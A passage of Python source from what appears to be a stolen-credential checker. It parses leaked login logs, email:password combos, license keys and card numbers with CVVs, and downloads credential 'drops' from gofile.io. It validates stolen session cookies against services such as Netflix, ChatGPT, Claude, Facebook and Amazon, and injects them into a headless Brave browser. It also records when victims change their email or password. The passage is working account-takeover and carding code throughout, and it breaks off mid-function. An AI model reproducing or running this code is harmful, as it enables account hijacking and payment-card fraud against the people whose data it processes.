            m_ulp = URL_LOGIN_PASS_RE.match(s)
            if m_ulp:
                login_val = m_ulp.group(1).strip()
                pwd_val = m_ulp.group(2).strip()
                extra = m_ulp.group(3).strip(" |")
                url_part = s.split(":", 2)[0] + ":" + s.split(":", 2)[1] if s.count(":") >= 2 else s
                raw_ulp = f"{url_part}:{login_val}:{pwd_val}"
                if raw_ulp not in seen:
                    seen.add(raw_ulp)
                    service = detect_combo_service(login_val, f"{extra} {url_part}", source_name)
                    items.append({
                        "email": login_val,
                        "password": pwd_val,
                        "raw": raw_ulp,
                        "service": service,
                        "endpoint_status": "UNVERIFIED",
                        "endpoint_detail": "ULP entry extracted",
                        "meta": f"URL: {url_part}" + (f" | {extra}" if extra else ""),
                        "source_file": source_name
                    })
    return items


def extract_activation_keys(text, source_name=""):
    """Extracts standalone activation/license keys (e.g. ExpressVPN keys, ESET keys, formatted serials)."""
    if not text:
        return []
    keys = []
    seen = set()
    for line in str(text).splitlines():
        s = line.strip()
        if not s:
            continue
        is_key = False
        if ACTIVATION_KEY_RE.match(s) and not s.isdigit():
            is_key = True
        elif FORMATTED_KEY_RE.match(s) and len(s) >= 12:
            is_key = True
        if is_key and s not in seen:
            seen.add(s)
            keys.append({
                "key": s,
                "length": len(s),
                "source_file": source_name
            })
    return keys


def try_fetch_and_unpack_drop(url, extract_root):
    os.makedirs(extract_root, exist_ok=True)
    session = requests.Session()
    session.headers.update(HEADERS)
    unpacked_files = []

    try:
        parsed = urlparse(url)
        host = parsed.netloc.lower()

        if "gofile.io" in host and "/d/" in parsed.path:
            content_id = parsed.path.rstrip("/").split("/")[-1]
            acc_resp = session.post("https://api.gofile.io/accounts", timeout=10)
            token = acc_resp.json().get("data", {}).get("token", "") if acc_resp.status_code == 200 else ""
            if token:
                info_resp = session.get(
                    f"https://api.gofile.io/contents/{content_id}?wt=4fd6sg89d7s6",
                    headers={"Authorization": f"Bearer {token}"},
                    timeout=10
                )
                if info_resp.status_code == 200:
                    children = info_resp.json().get("data", {}).get("children", {})
                    for _, item in (children or {}).items():
                        dl_link = item.get("link")
                        fname = item.get("name") or f"gofile_{content_id}.bin"
                        if dl_link:
                            r_file = session.get(dl_link, headers={"Cookie": f"accountToken={token}"}, timeout=20, stream=True)
                            if r_file.status_code == 200:
                                local_fp = os.path.join(extract_root, fname)
                                with open(local_fp, "wb") as out_f:
                                    for chunk in r_file.iter_content(8192):
                                        if chunk:
                                            out_f.write(chunk)
                                unpacked_files.extend(_maybe_unpack_zip(local_fp, extract_root))
            if unpacked_files:
                return f"Downloaded & Extracted ({len(unpacked_files)} file(s))", unpacked_files
            return "GoFile Protected / Empty / Unavailable", []

        resp = session.get(url, timeout=15, allow_redirects=True, stream=True)
        ctype = resp.headers.get("Content-Type", "").lower()
        cdisp = resp.headers.get("Content-Disposition", "")
        if resp.status_code == 200 and ("application/zip" in ctype or "application/octet-stream" in ctype or "text/plain" in ctype or "filename=" in cdisp):
            fname = os.path.basename(urlparse(resp.url).path) or f"drop_{int(time.time())}.bin"
            if "filename=" in cdisp:
                m_fn = re.search(r'filename="?([^";]+)"?', cdisp)
                if m_fn:
                    fname = m_fn.group(1)
            local_fp = os.path.join(extract_root, fname)
            with open(local_fp, "wb") as out_f:
                for chunk in resp.iter_content(8192):
                    if chunk:
                        out_f.write(chunk)
            unpacked_files.extend(_maybe_unpack_zip(local_fp, extract_root))
            return f"Downloaded ({len(unpacked_files)} file(s))", unpacked_files

        return f"Landing Page / Manual Download Required (HTTP {resp.status_code})", []
    except Exception as exc:
        return f"Fetch Error: {str(exc)[:55]}", []


def _maybe_unpack_zip(filepath, extract_root):
    results = []
    if filepath.lower().endswith(".zip") and zipfile.is_zipfile(filepath):
        sub_dir = os.path.join(extract_root, os.path.splitext(os.path.basename(filepath))[0] + "_unzipped")
        os.makedirs(sub_dir, exist_ok=True)
        try:
            with zipfile.ZipFile(filepath, "r") as zf:
                zf.extractall(sub_dir)
            for r, _, fs in os.walk(sub_dir):
                for f in fs:
                    ext = os.path.splitext(f)[1].lower()
                    if ext not in IGNORED_EXTENSIONS:
                        results.append(os.path.join(r, f))
        except Exception:
            pass
    else:
        results.append(filepath)
    return results


def extract_hotmail_mailpass_lines(text):
    if not text:
        return []
    pairs = []
    seen = set()
    for line in str(text).splitlines():
        s = line.strip()
        if not s or "@" not in s:
            continue
        if MAILPASS_LINE_RE.match(s):
            sep = ":" if ":" in s else ("|" if "|" in s else ";")
            parts = s.split(sep, 1)
            email = parts[0].strip().lower()
            pwd = parts[1].strip()
            if email and pwd and f"{email}:{pwd}" not in seen:
                seen.add(f"{email}:{pwd}")
                pairs.append({"email": email, "password": pwd, "raw": f"{email}:{pwd}"})
    return pairs


def check_hotmail_mailpass_once(email, password):
    session = requests.Session()
    session.headers.update(HEADERS)
    try:
        resp = session.get("https://login.live.com/", timeout=6, allow_redirects=True)
        if resp.status_code == 200 and ("login.live.com" in resp.url.lower() or "microsoftonline" in resp.text.lower()):
            return "MAILPASS_PARSED", f"MailPass ({email}) -> Endpoint Reachable"
        return "MAILPASS_UNVERIFIED", f"MailPass ({email}) -> HTTP {resp.status_code}"
    except Exception as exc:
        return "MAILPASS_ERROR", f"MailPass ({email}) -> Error: {str(exc)[:50]}"


def detect_topic_tag(clean_text):
    low = clean_text.lower()
    tags = []
    for _, info in PLATFORMS.items():
        if any(alias in low for alias in info["aliases"]):
            tags.append(info["name"])
    for extra_kw, label in [
        ("nordvpn", "NordVPN"),
        ("nord vpn", "NordVPN"),
        ("expressvpn", "ExpressVPN"),
        ("express vpn", "ExpressVPN"),
        ("vpn", "VPN"),
        ("stan", "Stan"),
        ("crunchyroll", "Crunchyroll"),
        ("deezer", "Deezer"),
        ("paramount", "Paramount+"),
        ("dazn", "DAZN"),
        ("shahid", "Shahid VIP"),
        ("duolingo", "Duolingo"),
        ("torbox", "TorBox"),
        ("capcut", "CapCut"),
        ("eset", "ESET"),
        ("iptv", "IPTV / M3U"),
        ("m3u", "IPTV / M3U"),
        ("iban", "Spain IBAN"),
        ("cc dumps", "CC Dumps"),
        ("brazzers", "Brazzers"),
        ("faphouse", "Faphouse"),
        ("fantasyhd", "FantasyHD"),
        ("hbo", "HBO"),
        ("onlyfans", "OnlyFans"),
        ("gemini pro", "Gemini Pro"),
        ("12 months free", "Gemini Pro"),
        ("4k", "4K UHD"),
        ("uhd", "4K UHD"),
        ("credit card", "Credit Cards"),
    ]:
        if extra_kw in low and label not in tags:
            tags.append(label)
    return tags if tags else ["General"]


def analyze_bin_entries(*texts):
    combined_raw = "\n".join(str(t) for t in texts if t)
    clean_text = normalize_unicode_text(combined_raw)
    if not clean_text.strip():
        return []

    fechas = [m.group(1).strip() for m in FECHA_LINE_RE.finditer(clean_text)]
    cvvs = [m.group(1).strip() for m in CVV_LINE_RE.finditer(clean_text)]
    ips = [m.group(1).strip() for m in IP_LINE_RE.finditer(clean_text)]
    topics = detect_topic_tag(clean_text)

    entries = []
    seen_keys = set()

    for m in PIPE_CARD_RE.finditer(clean_text):
        num = m.group(1).strip()
        mm = m.group(2).strip().zfill(2)
        yy = m.group(3).strip()
        cvv_val = m.group(4).strip()
        core_bin = num[:6]
        exp_val = f"{mm}/{yy}"
        ekey = f"{core_bin}|{num}|{exp_val}|{cvv_val}"
        if ekey not in seen_keys:
            seen_keys.add(ekey)
            entries.append({
                "bin": core_bin,
                "pattern": num,
                "fecha": exp_val,
                "cvv": cvv_val,
                "ip_region": ips[0] if ips else "N/A",
                "topics": topics
            })

    for m in BIN_LINE_RE.finditer(clean_text):
        token = m.group(1).strip()
        digits = re.sub(r"\D", "", token)
        if len(digits) >= 6:
            core_bin = digits[:6]
            ekey = f"{core_bin}|{token.upper()}"
            if ekey not in seen_keys:
                seen_keys.add(ekey)
                entries.append({
                    "bin": core_bin,
                    "pattern": token.upper(),
                    "fecha": fechas[0] if fechas else "N/A",
                    "cvv": cvvs[0] if cvvs else "N/A",
                    "ip_region": ips[0] if ips else "N/A",
                    "topics": topics
                })

    for m in CARD_NUMBER_RE.finditer(clean_text):
        num = m.group(1)
        core_bin = num[:6]
        ekey = f"{core_bin}|{num}"
        if ekey not in seen_keys:
            seen_keys.add(ekey)
            entries.append({
                "bin": core_bin,
                "pattern": num,
                "fecha": fechas[0] if fechas else "N/A",
                "cvv": cvvs[0] if cvvs else "N/A",
                "ip_region": ips[0] if ips else "N/A",
                "topics": topics
            })

    if not entries and (fechas or cvvs or ips or re.search(r"(?i)\b(?:bin|iban|cc dumps|credit card)\b", clean_text)):
        entries.append({
            "bin": "UNKNOWN",
            "pattern": "N/A",
            "fecha": fechas[0] if fechas else "N/A",
            "cvv": cvvs[0] if cvvs else "N/A",
            "ip_region": ips[0] if ips else "N/A",
            "topics": topics
        })

    return entries


def extract_bins_from_texts(*texts):
    entries = analyze_bin_entries(*texts)
    ordered = []
    seen = set()
    for e in entries:
        b = e.get("bin")
        if b and b != "UNKNOWN" and b not in seen:
            seen.add(b)
            ordered.append(b)
    return ordered


def load_json_file(path):
    with CACHE_LOCK:
        if not os.path.exists(path):
            return {}
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}


def save_json_file(path, data):
    with CACHE_LOCK:
        try:
            with open(path, "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
        except Exception:
            pass


def compute_session_hash(platform_key, ce_cookies, key_names):
    core_vals = [c["value"] for c in ce_cookies if c["name"] in key_names]
    if not core_vals:
        core_vals = [f"{c['name']}={c['value']}" for c in ce_cookies[:4]]
    raw_sig = f"{platform_key}:" + "|".join(sorted(core_vals))
    return hashlib.sha256(raw_sig.encode("utf-8", errors="ignore")).hexdigest()


def analyze_expiry(ce_cookies):
    now_ts = time.time()
    expirations = []
    for c in ce_cookies:
        exp = c.get("expirationDate")
        if isinstance(exp, (int, float)) and exp > 0:
            expirations.append(float(exp))

    if not expirations:
        return "Session / No Expiry", None

    soonest = min(expirations)
    days_left = (soonest - now_ts) / 86400.0
    if days_left <= 0:
        return "Expired", 0.0
    if days_left < 2:
        return f"Expiring Soon ({days_left:.1f}d)", round(days_left, 2)
    return f"{int(days_left)}d left", round(days_left, 2)


def extract_email_from_text(text):
    if not text:
        return ""
    match = re.search(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", text)
    return match.group(0).lower() if match else ""


def extract_username_from_text(account_info, response_text):
    if account_info:
        if account_info.startswith("@") or account_info.startswith("ID:"):
            return account_info.strip().lower()
    if response_text:
        m = re.search(r'"(?:username|user_name|screen_name|name)"\s*:\s*"([^"]{2,40})"', response_text, re.IGNORECASE)
        if m:
            return m.group(1).strip().lower()
    return ""


def evaluate_account_changes(platform_key, sig_hash, account_info, token_changed, response_text, history_data):
    changes = []
    buckets = set()

    if token_changed:
        changes.append("Token Refreshed")
        buckets.add("token_or_other")

    current_email = extract_email_from_text(account_info) or extract_email_from_text(response_text)
    current_user = extract_username_from_text(account_info, response_text)

    security_marker = ""
    if response_text:
        for kw in ["password_updated_at", "last_password_change", "passwordChangedAt", "security_updated"]:
            idx = response_text.lower().find(kw.lower())
            if idx != -1:
                security_marker = response_text[idx:idx + 80]
                break

    with CACHE_LOCK:
        prev = history_data.get(sig_hash, {})
        prev_email = prev.get("email", "")
        prev_user = prev.get("username", "")
        prev_sec = prev.get("security_marker", "")

        if current_email and prev_email and current_email != prev_email:
            changes.append(f"Email Changed ({prev_email} -> {current_email})")
            buckets.add("mail")

        if current_user and prev_user and current_user != prev_user:
            changes.append(f"Username Changed ({prev_user} -> {current_user})")
            buckets.add("username")

        if security_marker and prev_sec and security_marker != prev_sec:
            changes.append("Password / Security Changed")
            buckets.add("password")

        history_data[sig_hash] = {
            "platform": platform_key,
            "email": current_email or prev_email,
            "username": current_user or prev_user,
            "security_marker": security_marker or prev_sec,
            "last_seen": datetime.now().isoformat(timespec="seconds")
        }

    return changes, buckets


def get_brave_path():
    paths = [
        r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
        r"C:\Program Files (x86)\BraveSoftware\Brave-Browser\Application\brave.exe",
        os.path.expandvars(r"%LocalAppData%\BraveSoftware\Brave-Browser\Application\brave.exe"),
        r"D:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    ]
    return next((p for p in paths if os.path.exists(p)), None)


def collect_valid_candidate_files(root_folder):
    collected = []
    skipped = 0
    for current_root, dirs, files in os.walk(root_folder):
        dirs[:] = [d for d in dirs if not d.startswith("Gawhara_Results_") and not d.startswith("Gawhara_Exports")]
        for f in files:
            ext = os.path.splitext(f)[1].lower()
            full_path = os.path.join(current_root, f)
            if ext in IGNORED_EXTENSIONS:
                skipped += 1
                continue
            try:
                sz = os.path.getsize(full_path)
                if sz > 50 * 1024 * 1024 or sz < 6:
                    skipped += 1
                    continue
                collected.append(full_path)
            except OSError:
                skipped += 1
    return collected, skipped


def show_menu():
    os.system("cls" if os.name == "nt" else "clear")
    print(BANNER)
    print(f"{WHITE}{BOLD}  [ SELECT TARGET PLATFORM ]{RESET}\n")
    print(f"   {CYAN}[0]{RESET}  {BOLD}All / Mixed Cookies{RESET} {GRAY}(Deep-scan nested folders, Combos, ULP, Keys, BINs, M3U & Drops){RESET}\n")

    keys = list(PLATFORMS.keys())
    half = (len(keys) + 1) // 2
    for i in range(half):
        k1 = keys[i]
        col1 = f"   {CYAN}[{k1:<2}]{RESET} {PLATFORMS[k1]['name']:<22}"
        col2 = ""
        if i + half < len(keys):
            k2 = keys[i + half]
            col2 = f"   {CYAN}[{k2:<2}]{RESET} {PLATFORMS[k2]['name']}"
        print(col1 + col2)

    print(f"\n  {MAGENTA}----------------------------------------------------------------------------------------{RESET}")

    while True:
        choice = input(f"  {YELLOW}>> Enter your choice [0-{len(PLATFORMS)}]: {RESET}").strip()
        if choice == "0" or choice in PLATFORMS:
            return choice
        print(f"  {RED}[!] Invalid selection.{RESET}")


def _parse_single_segment(segment_text):
    cookies = {}
    domains = set()
    structured_list = []
    formats_found = []

    text = segment_text.strip()
    if not text:
        return {}, set(), "Unknown", []

    decoder = json.JSONDecoder()
    idx = 0
    length = len(text)
    json_found = False

    while idx < length:
        ch = text[idx]
        if ch not in "[{":
            idx += 1
            continue
        try:
            obj, end_idx = decoder.raw_decode(text, idx)
            idx = end_idx
        except json.JSONDecodeError:
            idx += 1
            continue

        if isinstance(obj, list):
            for item in obj:
                if isinstance(item, dict) and "name" in item and "value" in item:
                    name = str(item["name"]).strip()
                    val = str(item["value"]).strip()
                    if not is_sane_cookie_pair(name, val):
                        continue
                    dom = str(item.get("domain", "")).strip()
                    cookies[name] = val
                    if dom:
                        domains.add(dom.lstrip(".").lower())
                    structured_list.append(item)
                    json_found = True
        elif isinstance(obj, dict):
            if "name" in obj and "value" in obj:
                name = str(obj["name"]).strip()
                val = str(obj["value"]).strip()
                if is_sane_cookie_pair(name, val):
                    dom = str(obj.get("domain", "")).strip()
                    cookies[name] = val
                    if dom:
                        domains.add(dom.lstrip(".").lower())
                    structured_list.append(obj)
                    json_found = True
            else:
                for k, v in obj.items():
                    ks, vs = str(k).strip(), str(v).strip()
                    if is_sane_cookie_pair(ks, vs):
                        cookies[ks] = vs
                        structured_list.append({"name": ks, "value": vs})
                        json_found = True

    if json_found:
        formats_found.append("JSON")

    netscape_count = 0
    for line in text.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            dom = parts[0].strip()
            name = parts[5].strip()
            val = parts[6].strip()
            if is_sane_cookie_pair(name, val):
                netscape_count += 1
                if dom:
                    domains.add(dom.lstrip(".").lower())
                cookies[name] = val
                exp_val = int(parts[4].strip()) if parts[4].strip().isdigit() else None
                structured_list.append({
                    "domain": dom,
                    "path": parts[2].strip() or "/",
                    "secure": parts[3].strip().upper() == "TRUE",
                    "expirationDate": exp_val,
                    "name": name,
                    "value": val
                })

    if netscape_count > 0:
        formats_found.append("Netscape")

    header_hits = 0
    for line in text.splitlines():
        clean_line = line.strip()
        if not clean_line or clean_line.startswith("#"):
            continue
        if clean_line.lower().startswith(("http://", "https://")):
            continue
        if "@" in clean_line and ":" in clean_line and not clean_line.lower().startswith("cookie:"):
            continue
        if clean_line.lower().startswith("cookie:"):
            clean_line = clean_line[7:].strip()

        for pair in clean_line.split(";"):
            pair = pair.strip()
            if "=" not in pair or pair.startswith("{") or pair.startswith("["):
                continue
            k, v = pair.split("=", 1)
            k, v = k.strip(), v.strip().strip('"').strip(",")
            if is_sane_cookie_pair(k, v):
                if k not in cookies:
                    cookies[k] = v
                    structured_list.append({"name": k, "value": v})
                    header_hits += 1

    if header_hits > 0:
        formats_found.append("HeaderString")

    if not cookies:
        return {}, set(), "Unknown", []

    fmt_label = "+".join(formats_found) if formats_found else "Mixed"
    return cookies, domains, fmt_label, structured_list


def parse_cookie_chunks(filepath):
    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
        content = f.read().strip()

    if not content:
        return [], ""

    sep_pattern = re.compile(r"(?im)^(?:-{3,}|={3,}|\*{3,}|#{2,}\s*(?:account|session|cookie|part|set)\b.*)$")
    raw_parts = sep_pattern.split(content)
    non_empty_parts = [p.strip() for p in raw_parts if p.strip()]

    if len(non_empty_parts) > 1:
        parsed_chunks = []
        for idx, part in enumerate(non_empty_parts, 1):
            c_dict, doms, fmt, s_list = _parse_single_segment(part)
            if c_dict:
                parsed_chunks.append((c_dict, doms, fmt, s_list, f"_part{idx}"))
        if parsed_chunks:
            return parsed_chunks, content

    c_dict, doms, fmt, s_list = _parse_single_segment(content)
    if c_dict:
        return [(c_dict, doms, fmt, s_list, "")], content
    return [], content


def path_matches_platform(rel_path_lower, info):
    return any(alias in rel_path_lower for alias in info["aliases"])


def mentions_other_platform(rel_lower, target):
    for _, other in PLATFORMS.items():
        if other["key"] == target["key"]:
            continue
        if any(alias in rel_lower for alias in other["aliases"]):
            return True
    return False


def detect_matching_platforms(domains, cookies, rel_path, selected_choice):
    rel_lower = rel_path.lower()
    cookie_keys_present = set(cookies.keys())

    if selected_choice != "0":
        target = PLATFORMS[selected_choice]
        if domains:
            return [target] if any(any(d in dom for d in target["domains"]) for dom in domains) else []
        if path_matches_platform(rel_lower, target):
            return [target]
        if any(sig in cookie_keys_present for sig in target["cookie_keys"]) and not mentions_other_platform(rel_lower, target):
            return [target]
        return []

    matched = []
    for _, info in PLATFORMS.items():
        domain_match = any(any(d in dom for d in info["domains"]) for dom in domains)
        path_match = path_matches_platform(rel_lower, info)
        key_match = any(sig in cookie_keys_present for sig in info["cookie_keys"])

        if domain_match or path_match or key_match:
            if info["key"] in ["gemini", "youtube"] and not path_match:
                if not any(info["key"] in dom for dom in domains):
                    if any(p["key"] == "google" for p in matched):
                        continue
            matched.append(info)

    return matched


def prepare_cookies(structured_list, platform):
    ce_cookies = []
    seen = set()
    default_domain = platform["default_domain"].lstrip(".")
    allowed_domains = platform["domains"]

    for item in structured_list:
        name = str(item.get("name", "")).strip()
        val = str(item.get("value", "")).strip()
        if not is_sane_cookie_pair(name, val) or name in seen:
            continue

        raw_dom = str(item.get("domain") or "").strip().lower()
        is_google_auth = "google.com" in raw_dom
        if raw_dom and not any(ad in raw_dom for ad in allowed_domains) and not is_google_auth:
            continue

        domain = str(item.get("domain") or default_domain).strip()
        path = str(item.get("path") or "/").strip() or "/"
        secure = bool(item.get("secure", True))
        http_only = bool(item.get("httpOnly", False))

        if name.startswith("__Secure-") or name.startswith("__Host-"):
            secure = True
        if name.startswith("__Host-"):
            domain = domain.lstrip(".")
            path = "/"

        raw_ss = str(item.get("sameSite", "Lax")).strip().lower()
        if raw_ss in ["no_restriction", "none", "unrestricted"]:
            ce_ss, secure = "no_restriction", True
        elif raw_ss == "strict":
            ce_ss = "strict"
        else:
            ce_ss = "lax"

        ce_obj = {
            "domain": domain,
            "name": name,
            "value": val,
            "path": path,
            "secure": secure,
            "httpOnly": http_only,
            "sameSite": ce_ss
        }

        exp = item.get("expirationDate")
        if exp is not None:
            try:
                exp_f = float(exp)
                if exp_f > 0:
                    ce_obj["expirationDate"] = exp_f
            except (ValueError, TypeError):
                pass

        ce_cookies.append(ce_obj)
        seen.add(name)

    return ce_cookies


def classify_non_ready_category(platform, ce_cookies, days_left, raw_status, reason_hint=""):
    if days_left is not None and days_left <= 0:
        return "expired", reason_hint or "Cookie Expiration Passed"

    reason_low = (reason_hint or "").lower()
    if "expired" in reason_low or "expir" in reason_low:
        return "expired", reason_hint or "Session Expired"

    if raw_status == "ERROR" or any(k in reason_low for k in ["timeout", "error", "connection", "ui indicator", "slow verify", "drop link"]):
        return "notsure", reason_hint or "Indeterminate / Network or Drop Link"

    present_names = {c["name"] for c in ce_cookies}
    has_core = any(k in present_names for k in platform.get("cookie_keys", []))
    if not has_core or not ce_cookies:
        return "fake", reason_hint or "Missing Core Session Cookies / Corrupted Data"

    return "fake", reason_hint or "Session Rejected / Invalid Credentials"


def is_duplicate_session(sig_hash):
    with SEEN_TOKENS_LOCK:
        if sig_hash in SEEN_TOKEN_HASHES:
            return True
        SEEN_TOKEN_HASHES.add(sig_hash)
        return False


def check_with_requests_retried(platform, ce_cookies, retries=1, timeout=6.0):
    last_status = "ERROR"
    last_reason = "Network / Timeout Error"
    for attempt in range(retries + 1):
        status, changed, final_ce, account_info, resp_text, reason = check_with_requests_once(platform, ce_cookies, timeout=timeout)
        if status != "ERROR":
            return status, changed, final_ce, account_info, resp_text, reason
        last_status = status
        last_reason = reason or "Network / Timeout Error"
        if attempt < retries:
            time.sleep(0.3)
    return last_status, False, [], "", "", last_reason


def check_with_requests_once(platform, ce_cookies, timeout=6.0):
    session = requests.Session()
    session.headers.update(HEADERS)
    orig_dict = {}
    for c in ce_cookies:
        session.cookies.set(c["name"], c["value"])
        orig_dict[c["name"]] = c["value"]

    try:
        resp = session.get(platform["api_url"], timeout=timeout, allow_redirects=True)
        new_dict = session.cookies.get_dict()
        changed = any(
            k in orig_dict and orig_dict[k] != v and v and v.lower() != "deleted"
            for k, v in new_dict.items()
        )

        key = platform["key"]
        account_info = "Active Session"
        resp_text = resp.text[:4000] if resp.text else ""

        if key == "netflix":
            has_nf = bool(new_dict.get("NetflixId") or new_dict.get("SecureNetflixId"))
            valid = resp.status_code == 200 and has_nf and not any(b in resp.url.lower() for b in platform["bad_urls"])
        elif key == "chatgpt":
            valid = resp.status_code == 200 and ("email" in resp.text or "id" in resp.text)
            if valid:
                try:
                    info_json = resp.json()
                    user_obj = info_json.get("user") if isinstance(info_json, dict) else {}
                    email = (user_obj or {}).get("email") or info_json.get("email", "")
                    if email:
                        account_info = email
                except Exception:
                    pass
        elif key == "claude":
            valid = resp.status_code == 200 and "uuid" in resp.text
        elif key == "roblox":
            valid = resp.status_code == 200 and '"id":' in resp.text
            if valid:
                try:
                    info_json = resp.json()
                    uname = info_json.get("name", "")
                    if uname:
                        account_info = f"@{uname}"
                except Exception:
                    pass
        elif key == "spotify":
            valid = resp.status_code == 200 and '"isLoggedIn":true' in resp.text.replace(" ", "")
        elif key == "tiktok":
            valid = resp.status_code == 200 and '"user_id"' in resp.text
        elif key == "kick":
            valid = resp.status_code == 200 and '"email"' in resp.text
            if valid:
                try:
                    info_json = resp.json()
                    uname = info_json.get("username") or info_json.get("email", "")
                    if uname:
                        account_info = uname
                except Exception:
                    pass
        elif key == "facebook":
            c_user = session.cookies.get_dict().get("c_user", "")
            valid = resp.status_code == 200 and bool(c_user) and "/login" not in resp.url.lower()
            if valid and c_user:
                account_info = f"ID: {c_user}"
        elif key == "amazon":
            valid = resp.status_code == 200 and "/ap/signin" not in resp.url.lower() and "nav-your-account" in resp.text
        else:
            valid = resp.status_code == 200 and not any(b in resp.url.lower() for b in platform["bad_urls"])

        if not valid:
            reason = f"HTTP {resp.status_code} / Auth Check Failed"
            return "DEAD", changed, [], "", resp_text, reason

        for c in ce_cookies:
            if c["name"] in new_dict and new_dict[c["name"]]:
                c["value"] = new_dict[c["name"]]

        return ("WORKING_CHANGED" if changed else "WORKING_UNCHANGED"), changed, ce_cookies, account_info, resp_text, ""
    except Exception as exc:
        return "ERROR", False, [], "", "", f"Request Error: {str(exc)[:60]}"


def slow_background_verify_candidate(candidate, slow_delay_sec=2.5):
    time.sleep(min(1.5, max(0.3, float(slow_delay_sec))))
    platform = candidate["platform"]
    ce_cookies = [dict(c) for c in candidate["ce_cookies"]]

    status, changed, final_ce, account_info, resp_text, reason = check_with_requests_retried(
        platform, ce_cookies, retries=0, timeout=8.0
    )

    present_names = {c.get("name") for c in (final_ce or ce_cookies)}
    core_keys = set(platform.get("cookie_keys", []))
    has_core_cookie = bool(present_names & core_keys) if core_keys else True

    if status in ["WORKING_UNCHANGED", "WORKING_CHANGED"] and has_core_cookie:
        return True, changed, (final_ce or ce_cookies), (account_info or candidate["account_info"]), resp_text, ""

    fail_reason = reason or ("Missing Core Session Key on Slow Re-Check" if not has_core_cookie else "Failed Slow Background Double-Check")
    return False, False, ce_cookies, "", resp_text, fail_reason


def start_slow_background_worker(slow_queue, stop_event, slow_delay_sec, out_root, results_records, change_log_records, diagnostics_records, bins_records, cache_data, history_data, use_cache, stats_lock_holder):
    def _worker():
        while not stop_event.is_set() or not slow_queue.empty():
            try:
                cand = slow_queue.get(timeout=0.3)
            except queue.Empty:
                continue

            try:
                verified, changed, final_ce, account_info, resp_text, fail_reason = slow_background_verify_candidate(cand, slow_delay_sec=slow_delay_sec)
                extra_entries = analyze_bin_entries(account_info, resp_text)
                merged_entries = cand["bin_entries"] + extra_entries
                merged_bins = list(dict.fromkeys(cand["bins"] + extract_bins_from_texts(account_info, resp_text)))
                now_ts = time.time()

                if verified:
                    changes_list, change_buckets = evaluate_account_changes(
                        cand["platform"]["key"], cand["sig_hash"], account_info, changed, resp_text, history_data
                    )
                    if passes_filters(cand["days_left"], changes_list, cand["min_days_filter"], cand["only_changed_filter"]):
                        save_ready_outputs(
                            out_root, cand["platform"], cand["fmt"], cand["out_filename"], cand["filepath"], final_ce,
                            changed, account_info, cand["expiry_info"], changes_list, change_buckets,
                            merged_bins, merged_entries, results_records, change_log_records, bins_records
                        )
                        if use_cache:
                            with CACHE_LOCK:
                                cache_data[cand["sig_hash"]] = {
                                    "ts": now_ts,
                                    "status": "WORKING_CHANGED" if (changed or changes_list) else "WORKING_UNCHANGED",
                                    "account": account_info,
                                    "bins": merged_bins,
                                    "bin_entries": merged_entries,
                                    "double_checked": True
                                }
                        with stats_lock_holder["lock"]:
                            stats_lock_holder["confirmed_ready"] += 1
                else:
                    cat, diag_reason = classify_non_ready_category(
                        cand["platform"], final_ce, cand["days_left"], "DEAD", f"Slow Double-Check Failed: {fail_reason}"
                    )
                    save_categorized_file(out_root, cat, cand["out_filename"], cand["filepath"])
                    if use_cache:
                        with CACHE_LOCK:
                            cache_data[cand["sig_hash"]] = {
                                "ts": now_ts,
                                "status": "DEAD",
                                "category": cat,
                                "account": "",
                                "bins": merged_bins,
                                "bin_entries": merged_entries,
                                "double_checked": True
                            }
                    with RECORDS_LOCK:
                        diagnostics_records.append({
                            "file": cand["label_path"],
                            "category": cat,
                            "platform": cand["platform"]["name"],
                            "bins": merged_bins,
                            "reason": diag_reason
                        })
                    with stats_lock_holder["lock"]:
                        stats_lock_holder["demoted_false_positive"] += 1
                        stats_lock_holder["non_ready_count"] += 1
            finally:
                slow_queue.task_done()

    t = threading.Thread(target=_worker, daemon=True)
    t.start()
    return t


def init_brave_driver(brave_exe, show_browser):
    print(f"  {YELLOW}[*] Starting Brave Engine (with 12s startup guard)...{RESET}", flush=True)
    opts = Options()
    opts.binary_location = brave_exe
    if not show_browser:
        opts.add_argument("--headless=new")
    opts.add_argument("--disable-gpu")
    opts.add_argument("--no-sandbox")
    opts.add_argument("--disable-dev-shm-usage")
    opts.add_argument("--log-level=3")
    opts.add_argument("--blink-settings=imagesEnabled=false")
    opts.page_load_strategy = "eager"
    opts.add_experimental_option("excludeSwitches", ["enable-logging"])
    opts.add_experimental_option("prefs", {"profile.managed_default_content_settings.images": 2})

    holder = {"driver": None, "error": None}

    def _launch():
        try:
            d = webdriver.Chrome(options=opts)
            d.set_page_load_timeout(10)
            holder["driver"] = d
        except Exception as exc:
            holder["error"] = exc

    th = threading.Thread(target=_launch, daemon=True)
    th.start()
    th.join(timeout=12.0)

    if holder["driver"] is not None:
        print(f"  {GREEN}[✓] Brave Engine Ready!{RESET}", flush=True)
        return holder["driver"]

    if holder["error"] is not None:
        print(f"  {RED}[!] Brave Engine failed to start: {str(holder['error'])[:80]}{RESET}", flush=True)
    else:
        print(f"  {YELLOW}[!] Brave Engine timed out during startup — skipping Brave fallback.{RESET}", flush=True)
    return None


def check_with_existing_brave(driver, platform, ce_cookies):
    orig_dict = {c["name"]: c["value"] for c in ce_cookies}
    try:
        driver.get(platform["url"])
        time.sleep(0.5)
        driver.delete_all_cookies()

        added = 0
        for c in ce_cookies:
            sel_cookie = {
                "name": c["name"],
                "value": c["value"],
                "path": c["path"] or "/",
                "secure": bool(c["secure"])
            }
            if c.get("domain"):
                dom_clean = c["domain"].lstrip(".")
                if dom_clean in driver.current_url or platform["default_domain"].lstrip(".") in dom_clean:
                    sel_cookie["domain"] = c["domain"]
            try:
                driver.add_cookie(sel_cookie)
                added += 1
            except Exception:
                try:
                    sel_cookie.pop("domain", None)
                    driver.add_cookie(sel_cookie)
                    added += 1
                except Exception:
                    pass

        if added == 0:
            return "DEAD", False, [], "", "", "Could Not Inject Any Cookie into Domain"

        driver.get(platform["url"])
        time.sleep(1.5)

        current_url = driver.current_url.lower()
        if any(b.lower() in current_url for b in platform.get("bad_urls", [])):
